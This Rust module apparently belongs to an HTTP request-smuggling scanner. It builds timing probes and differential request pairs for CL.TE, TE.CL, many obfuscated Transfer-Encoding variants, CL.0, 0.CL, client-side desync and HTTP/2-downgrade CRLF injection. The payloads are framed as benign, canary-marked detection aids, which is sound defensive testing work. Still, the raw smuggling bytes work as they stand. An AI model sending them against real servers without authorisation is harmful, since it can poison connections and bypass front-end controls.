//! The smuggling techniques and the exact bytes each one sends.
//!
//! Each technique produces two kinds of request:
//!
//! * a **timing** request, safe to send on its own: against a vulnerable pair
//!   it makes the back-end wait for bytes that never arrive, so the response
//!   is delayed (or never comes). It poisons nothing — only the attacker's
//!   own connection stalls.
//! * a **differential** pair — an *attack* request that smuggles a prefix,
//!   then the attacker's *own* follow-up `GET` on the same connection. On a
//!   vulnerable pair the smuggled prefix corrupts the follow-up so it draws a
//!   different response (an unknown method is `405`/`400`). Both requests are
//!   the attacker's; nothing waits for another user.
//!
//! The payloads are the canonical PortSwigger ones (CL.TE / TE.CL) and, for
//! TE.TE, a CL.TE-shaped timing probe whose `Transfer-Encoding` header is
//! obfuscated so that exactly one server on the path honours it.

use crate::h2::H2Request;
use crate::request::{clean_get, write_request};

/// A `Transfer-Encoding` obfuscation that one server may honour and another
/// ignore. `lines` are the raw header line(s) written in place of a plain
/// `Transfer-Encoding: chunked`.
#[derive(Debug, Clone, Copy)]
pub struct TeObfuscation {
    pub name: &'static str,
    pub lines: &'static [&'static str],
}

/// The obfuscations tried for TE.TE. Each is paired with a `Content-Length`
/// so a server that ignores the obfuscated header falls back to `CL`.
pub const TE_OBFUSCATIONS: &[TeObfuscation] = &[
    TeObfuscation {
        name: "space-before-colon",
        lines: &["Transfer-Encoding : chunked"],
    },
    TeObfuscation {
        name: "tab-before-value",
        lines: &["Transfer-Encoding:\tchunked"],
    },
    TeObfuscation {
        name: "leading-space-fold",
        lines: &[" Transfer-Encoding: chunked"],
    },
    TeObfuscation {
        name: "vertical-tab",
        lines: &["Transfer-Encoding:\x0bchunked"],
    },
    TeObfuscation {
        name: "duplicate-header",
        lines: &["Transfer-Encoding: chunked", "Transfer-Encoding: identity"],
    },
    TeObfuscation {
        name: "quoted-value",
        lines: &["Transfer-Encoding: \"chunked\""],
    },
    TeObfuscation {
        name: "bad-name-suffix",
        lines: &["Transfer-Encoding: chunkedX"],
    },
    TeObfuscation {
        name: "underscore-name",
        lines: &["Transfer_Encoding: chunked"],
    },
    TeObfuscation {
        name: "form-feed-before-value",
        lines: &["Transfer-Encoding:\x0cchunked"],
    },
    TeObfuscation {
        name: "cr-before-value",
        lines: &["Transfer-Encoding:\rchunked"],
    },
    TeObfuscation {
        name: "cr-after-name",
        lines: &["Transfer-Encoding\r: chunked"],
    },
    TeObfuscation {
        name: "fold-after-name",
        lines: &["Transfer-Encoding\n : chunked"],
    },
    TeObfuscation {
        name: "reversed-duplicate",
        lines: &["Transfer-Encoding: identity", "Transfer-Encoding: chunked"],
    },
    TeObfuscation {
        name: "comma-chunked-identity",
        lines: &["Transfer-Encoding: chunked, identity"],
    },
    TeObfuscation {
        name: "comma-identity-chunked",
        lines: &["Transfer-Encoding: identity, chunked"],
    },
    TeObfuscation {
        name: "null-in-value",
        lines: &["Transfer-Encoding: chunked\x00"],
    },
];

/// Which desync a technique targets.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Technique {
    /// Front-end `Content-Length`, back-end `Transfer-Encoding`.
    ClTe,
    /// Front-end `Transfer-Encoding`, back-end `Content-Length`.
    TeCl,
    /// Both support `Transfer-Encoding`; an obfuscated header splits them.
    TeTe(&'static str),
    /// CL.0: the front-end forwards a `Content-Length` body the back-end does
    /// not read (it treats the endpoint as bodiless), so the body is parsed as
    /// the start of the next request. Differential only — no timing hang.
    ClZero,
    /// 0.CL: the front-end treats the request as bodiless and does not forward
    /// the `Content-Length` body, but the back-end honours `Content-Length` and
    /// waits for bytes that never arrive. Timing hang plus differential.
    ZeroCl,
    /// Client-side desync: a single server treats a request body it should not
    /// have as the start of a second request on the same keep-alive connection,
    /// so the attacker's own follow-up draws a smuggled response. Detection
    /// only — the smuggled prefix is benign and read back on the scanner's own
    /// connection, never a victim's. Differential only, like CL.0.
    ClientDesync,
    /// Connection-state / first-request routing: the first request on a
    /// connection governs how later requests on the same connection are routed
    /// or validated, so a benign prior request changes how the follow-up is
    /// answered. Detection only — no payload is smuggled; the probe merely
    /// reuses the connection and compares the follow-up to the same request
    /// sent first. Differential only (the server answers promptly).
    ConnState,
    /// HTTP/2-downgrade: a lying `content-length` on an HTTP/2 request the
    /// front-end forwards verbatim to an HTTP/1.1 back-end.
    H2Cl,
    /// HTTP/2-downgrade: a forbidden `transfer-encoding` header forwarded on
    /// downgrade.
    H2Te,
    /// HTTP/2-downgrade: CRLF injected into an HTTP/2 header value, which
    /// splits into extra request lines on downgrade (request splitting).
    H2Crlf,
}

impl Technique {
    /// A stable id used in finding check-ids and the technique list.
    pub fn id(&self) -> String {
        match self {
            Technique::ClTe => "cl.te".into(),
            Technique::TeCl => "te.cl".into(),
            Technique::TeTe(name) => format!("te.te/{name}"),
            Technique::ClZero => "cl.0".into(),
            Technique::ZeroCl => "0.cl".into(),
            Technique::ClientDesync => "client-desync".into(),
            Technique::ConnState => "conn-state".into(),
            Technique::H2Cl => "h2.cl".into(),
            Technique::H2Te => "h2.te".into(),
            Technique::H2Crlf => "h2.crlf".into(),
        }
    }

    pub fn label(&self) -> &'static str {
        match self {
            Technique::ClTe => "CL.TE",
            Technique::TeCl => "TE.CL",
            Technique::TeTe(_) => "TE.TE",
            Technique::ClZero => "CL.0",
            Technique::ZeroCl => "0.CL",
            Technique::ClientDesync => "Client-side desync",
            Technique::ConnState => "Connection-state reuse",
            Technique::H2Cl => "H2.CL",
            Technique::H2Te => "H2.TE",
            Technique::H2Crlf => "H2.CRLF",
        }
    }

    /// True for the HTTP/2-downgrade techniques, which send HTTP/2 requests
    /// rather than raw HTTP/1 bytes.
    pub fn is_h2(&self) -> bool {
        matches!(self, Technique::H2Cl | Technique::H2Te | Technique::H2Crlf)
    }

    /// Whether a timing probe is meaningful for this technique. Most techniques
    /// leave the back-end waiting for bytes, so a hang is the first signal and
    /// the differential rounds only run if it is seen. CL.0, client-side desync
    /// and connection-state reuse are the exceptions: the server answers the
    /// first request promptly and the effect shows only in the follow-up, so
    /// there is no hang and detection is differential-only.
    pub fn probes_timing(&self) -> bool {
        !matches!(
            self,
            Technique::ClZero | Technique::ClientDesync | Technique::ConnState
        )
    }

    /// A short phrase naming what changed the follow-up, for the finding
    /// detail. Connection-state reuse smuggles nothing — the follow-up changes
    /// because a benign earlier request was seen on the connection.
    pub fn mechanism(&self) -> &'static str {
        match self {
            Technique::ConnState => {
                "a benign earlier request on the connection changed how the follow-up was answered"
            }
            _ if self.probes_timing() => {
                "the timing probe stalled and the smuggled prefix changed the follow-up response"
            }
            _ => "the smuggled request in the body changed the follow-up response",
        }
    }

    /// The `signal` string recorded on a finding: `timing+differential` for
    /// the techniques that also hang, `differential` for the differential-only
    /// ones.
    pub fn signal(&self) -> &'static str {
        if self.probes_timing() {
            "timing+differential"
        } else {
            "differential"
        }
    }

    /// CWE-444: inconsistent interpretation of HTTP requests.
    pub fn cwe(&self) -> u32 {
        444
    }

    /// The `Transfer-Encoding` header line(s) this technique writes.
    fn te_lines(&self) -> Vec<String> {
        match self {
            Technique::ClTe | Technique::TeCl => vec!["Transfer-Encoding: chunked".into()],
            Technique::TeTe(name) => TE_OBFUSCATIONS
                .iter()
                .find(|o| o.name == *name)
                .map(|o| o.lines.iter().map(|l| l.to_string()).collect())
                .unwrap_or_else(|| vec!["Transfer-Encoding: chunked".into()]),
            // CL.0 / 0.CL / client-side desync use a plain Content-Length, no
            // Transfer-Encoding; connection-state reuse smuggles nothing; the
            // HTTP/2 techniques do not use HTTP/1 header lines at all.
            Technique::ClZero
            | Technique::ZeroCl
            | Technique::ClientDesync
            | Technique::ConnState
            | Technique::H2Cl
            | Technique::H2Te
            | Technique::H2Crlf => Vec::new(),
        }
    }

    /// The timing probe bytes. A vulnerable pair delays or never answers it.
    pub fn timing_request(&self, host: &str, target: &str) -> Vec<u8> {
        let te = self.te_lines();
        match self {
            // Front-end CL forwards only 4 bytes (`1\r\nA`); the TE back-end
            // reads chunk size 1, one byte, then waits for the next chunk.
            Technique::ClTe | Technique::TeTe(_) => {
                let mut lines = vec![format!("Host: {host}")];
                lines.extend(te);
                lines.push("Content-Length: 4".into());
                write_request("POST", target, &lines, b"1\r\nA\r\nX")
            }
            // Front-end TE reads the `0` terminator and forwards a 5-byte
            // body; the CL back-end waits for the 6th byte.
            Technique::TeCl => {
                let mut lines = vec![format!("Host: {host}")];
                lines.push("Content-Length: 6".into());
                lines.extend(te);
                write_request("POST", target, &lines, b"0\r\n\r\nX")
            }
            // 0.CL: the front-end treats the request as bodiless and forwards
            // only the head; the `Content-Length` back-end then waits for a
            // body that never comes, so the connection hangs.
            Technique::ZeroCl => {
                let lines = vec![format!("Host: {host}"), "Content-Length: 8".into()];
                write_request("POST", target, &lines, b"")
            }
            // CL.0, client-side desync and connection-state reuse have no
            // timing hang (the server answers promptly); the stepper skips the
            // timing probe, so this value is unused.
            Technique::ClZero | Technique::ClientDesync | Technique::ConnState => {
                clean_get(target, host)
            }
            // HTTP/2 techniques build an H2Request instead; see h2_timing.
            Technique::H2Cl | Technique::H2Te | Technique::H2Crlf => clean_get(target, host),
        }
    }

    /// The differential pair: the attack request, then the attacker's own
    /// follow-up `GET`. On a vulnerable pair the follow-up draws a different
    /// response than [`clean_victim`]. The `canary` is a short token placed in
    /// the smuggled path so a reflected prefix is attributable to this probe.
    pub fn differential(&self, host: &str, target: &str, canary: &str) -> (Vec<u8>, Vec<u8>) {
        let victim = clean_get(target, host);
        let te = self.te_lines();
        let attack = match self {
            // Smuggle a single leading `G`. The TE back-end ends request 1 at
            // the `0` chunk, leaving `G` to prefix the follow-up: `GGET …`.
            Technique::ClTe | Technique::TeTe(_) => {
                let body = b"0\r\n\r\nG";
                let mut lines = vec![format!("Host: {host}")];
                lines.push(format!("Content-Length: {}", body.len()));
                lines.extend(te);
                write_request("POST", target, &lines, body)
            }
            // Smuggle a whole request. The CL back-end stops after 4 body
            // bytes (`2b\r\n`), so the smuggled `GET /<canary>` is parsed as
            // the next request and answered oddly (404/405).
            Technique::TeCl => {
                let smuggled = format!(
                    "GET /{canary} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 10\r\n\r\nx="
                );
                let body = format!("{:x}\r\n{smuggled}\r\n0\r\n\r\n", smuggled.len());
                let mut lines = vec![format!("Host: {host}")];
                lines.push("Content-Length: 4".into());
                lines.extend(te);
                write_request("POST", target, &lines, body.as_bytes())
            }
            // CL.0: the back-end does not read the body, so the smuggled
            // request in the body is parsed as the next request on the
            // connection and the attacker's own follow-up is answered oddly.
            Technique::ClZero => {
                let smuggled =
                    format!("GET /{canary} HTTP/1.1\r\nHost: {host}\r\nFoo: bar\r\n\r\n");
                let mut lines = vec![format!("Host: {host}")];
                lines.push(format!("Content-Length: {}", smuggled.len()));
                write_request("POST", target, &lines, smuggled.as_bytes())
            }
            // 0.CL: the front-end drops the body, so the back-end keeps waiting
            // for the declared bytes and consumes the start of the follow-up as
            // this request's body, shifting the follow-up's response.
            Technique::ZeroCl => {
                let lines = vec![format!("Host: {host}"), "Content-Length: 8".into()];
                write_request("POST", target, &lines, b"")
            }
            // Client-side desync: one server treats the request body as a second
            // request on the same connection, so the smuggled `GET /<canary>` is
            // answered oddly on the attacker's own follow-up. Wire-identical to
            // CL.0 (a single server, body ignored and re-parsed), but kept a
            // technique of its own for the distinct finding text and reference.
            Technique::ClientDesync => {
                let smuggled =
                    format!("GET /{canary} HTTP/1.1\r\nHost: {host}\r\nFoo: bar\r\n\r\n");
                let mut lines = vec![format!("Host: {host}")];
                lines.push(format!("Content-Length: {}", smuggled.len()));
                write_request("POST", target, &lines, smuggled.as_bytes())
            }
            // Connection-state / first-request routing: a benign first request
            // to the site root (nothing smuggled), then the clean follow-up to
            // the real target. If a prior request on the connection changes how
            // the target is routed or validated, the follow-up differs from the
            // same request sent first on its own connection. The canary marks
            // the probe without altering routing.
            Technique::ConnState => {
                let lines = vec![format!("Host: {host}"), format!("X-Oxs-Probe: {canary}")];
                write_request("GET", "/", &lines, b"")
            }
            // HTTP/2 techniques build H2Requests instead; see h2_differential.
            Technique::H2Cl | Technique::H2Te | Technique::H2Crlf => clean_get(target, host),
        };
        (attack, victim)
    }
}

/// A clean follow-up `GET`, the differential baseline (sent alone).
pub fn clean_victim(host: &str, target: &str) -> Vec<u8> {
    clean_get(target, host)
}

// HTTP/2-downgrade payloads. A marker in the smuggled request-target
// (`?__oxs=timing` / `?__oxs=attack`) names the probe for analysis and lets a
// lab recognise it without decoding HPACK; the random `canary` makes each run
// distinct. The pseudo-headers stay well-formed so the front-end accepts the
// request; the smuggling lives in a header the front-end should reject
// (`content-length` mismatch, `transfer-encoding`) or in CRLF inside a value.
impl Technique {
    fn h2_base(
        &self,
        method: &str,
        scheme: &str,
        host: &str,
        target: &str,
    ) -> Vec<(Vec<u8>, Vec<u8>)> {
        vec![
            (b":method".to_vec(), method.as_bytes().to_vec()),
            (b":scheme".to_vec(), scheme.as_bytes().to_vec()),
            (b":authority".to_vec(), host.as_bytes().to_vec()),
            (b":path".to_vec(), target.as_bytes().to_vec()),
        ]
    }

    /// A clean HTTP/2 `GET`: the baseline and the differential follow-up.
    pub fn h2_clean(&self, scheme: &str, host: &str, target: &str) -> H2Request {
        let mut headers = self.h2_base("GET", scheme, host, target);
        headers.push((b"accept".to_vec(), b"*/*".to_vec()));
        H2Request {
            headers,
            body: Vec::new(),
        }
    }

    /// The HTTP/2-downgrade timing probe: on a vulnerable pair the back-end is
    /// left waiting for body bytes that never arrive, so the stream hangs.
    pub fn h2_timing(&self, scheme: &str, host: &str, target: &str, canary: &str) -> H2Request {
        let smuggled_path = format!("/{canary}?__oxs=timing");
        match self {
            // content-length: 0, but a DATA body that is the start of a second
            // request declaring a body that never comes.
            Technique::H2Cl => {
                let mut headers = self.h2_base("POST", scheme, host, target);
                headers.push((b"content-length".to_vec(), b"0".to_vec()));
                let body = format!(
                    "GET {smuggled_path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 30\r\n\r\n"
                );
                H2Request {
                    headers,
                    body: body.into_bytes(),
                }
            }
            // transfer-encoding: chunked, with a body that is not a valid
            // terminated chunk stream — the chunk-parsing back-end waits.
            Technique::H2Te => {
                let mut headers = self.h2_base("POST", scheme, host, target);
                headers.push((b"transfer-encoding".to_vec(), b"chunked".to_vec()));
                let body = format!(
                    "GET {smuggled_path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 30\r\n\r\n"
                );
                H2Request {
                    headers,
                    body: body.into_bytes(),
                }
            }
            // CRLF in a header value injects a Content-Length header and the
            // start of a second request on downgrade.
            Technique::H2Crlf => {
                let mut headers = self.h2_base("GET", scheme, host, target);
                let value = format!(
                    "x\r\nContent-Length: 30\r\n\r\nGET {smuggled_path} HTTP/1.1\r\nHost: {host}"
                );
                headers.push((b"x-oxs".to_vec(), value.into_bytes()));
                H2Request {
                    headers,
                    body: Vec::new(),
                }
            }
            _ => self.h2_clean(scheme, host, target),
        }
    }

    /// The HTTP/2-downgrade differential attack: smuggles a benign request so
    /// that the scanner's own follow-up draws a different response.
    pub fn h2_differential(
        &self,
        scheme: &str,
        host: &str,
        target: &str,
        canary: &str,
    ) -> (H2Request, H2Request) {
        let smuggled_path = format!("/{canary}?__oxs=attack");
        let attack = match self {
            Technique::H2Cl => {
                let mut headers = self.h2_base("POST", scheme, host, target);
                headers.push((b"content-length".to_vec(), b"0".to_vec()));
                let body = format!("GET {smuggled_path} HTTP/1.1\r\nHost: {host}\r\nFoo: bar");
                H2Request {
                    headers,
                    body: body.into_bytes(),
                }
            }
            Technique::H2Te => {
                let mut headers = self.h2_base("POST", scheme, host, target);
                headers.push((b"transfer-encoding".to_vec(), b"chunked".to_vec()));
                // A terminated chunk stream carrying the smuggled prefix.
                let smuggled = format!("GET {smuggled_path} HTTP/1.1\r\nHost: {host}\r\nFoo: ");
                let body = format!("{:x}\r\n{smuggled}\r\n0\r\n\r\n", smuggled.len());
                H2Request {
                    headers,
                    body: body.into_bytes(),
                }
            }
            Technique::H2Crlf => {
                let mut headers = self.h2_base("GET", scheme, host, target);
                let value =
                    format!("x\r\n\r\nGET {smuggled_path} HTTP/1.1\r\nHost: {host}\r\nFoo: bar");
                headers.push((b"x-oxs".to_vec(), value.into_bytes()));
                H2Request {
                    headers,
                    body: Vec::new(),
                }
            }
            _ => self.h2_clean(scheme, host, target),
        };
        (attack, self.h2_clean(scheme, host, target))
    }
}

/// Every technique a scan runs, CL.TE and TE.CL first, then each TE.TE
/// obfuscation, then the HTTP/2-downgrade techniques.
pub fn catalogue() -> Vec<Technique> {
    let mut v = vec![Technique::ClTe, Technique::TeCl];
    v.extend(TE_OBFUSCATIONS.iter().map(|o| Technique::TeTe(o.name)));
    v.extend([Technique::ClZero, Technique::ZeroCl]);
    v.push(Technique::ClientDesync);
    v.push(Technique::ConnState);
    v.extend([Technique::H2Cl, Technique::H2Te, Technique::H2Crlf]);
    v
}

/// A one-line description of a technique, for the `techniques` listing.
pub fn describe(t: &Technique) -> String {
    match t {
        Technique::ClTe => {
            "Front-end honours Content-Length, back-end honours Transfer-Encoding".into()
        }
        Technique::TeCl => {
            "Front-end honours Transfer-Encoding, back-end honours Content-Length".into()
        }
        Technique::TeTe(name) => {
            format!("Both honour Transfer-Encoding; obfuscation {name:?} splits them")
        }
        Technique::ClZero => {
            "CL.0: the front-end sends a Content-Length body the back-end does not read, so \
             the body is parsed as the next request"
                .into()
        }
        Technique::ZeroCl => {
            "0.CL: the front-end drops the body but the back-end waits for the Content-Length \
             bytes, consuming the start of the next request"
                .into()
        }
        Technique::ClientDesync => {
            "Client-side desync: a single server parses the request body as a second request \
             on the same connection, poisoning the scanner's own follow-up (detection only)"
                .into()
        }
        Technique::ConnState => {
            "Connection-state reuse: the first request on a connection governs routing or \
             validation for later requests on it, so a benign earlier request changes the \
             follow-up (first-request routing / connection locking; detection only)"
                .into()
        }
        Technique::H2Cl => {
            "HTTP/2 downgrade: a lying Content-Length on an HTTP/2 request the front-end \
             forwards to an HTTP/1.1 back-end"
                .into()
        }
        Technique::H2Te => {
            "HTTP/2 downgrade: a forbidden Transfer-Encoding header forwarded to the \
             HTTP/1.1 back-end"
                .into()
        }
        Technique::H2Crlf => {
            "HTTP/2 downgrade: CRLF injected into a header value splits into extra request \
             lines on downgrade"
                .into()
        }
    }
}
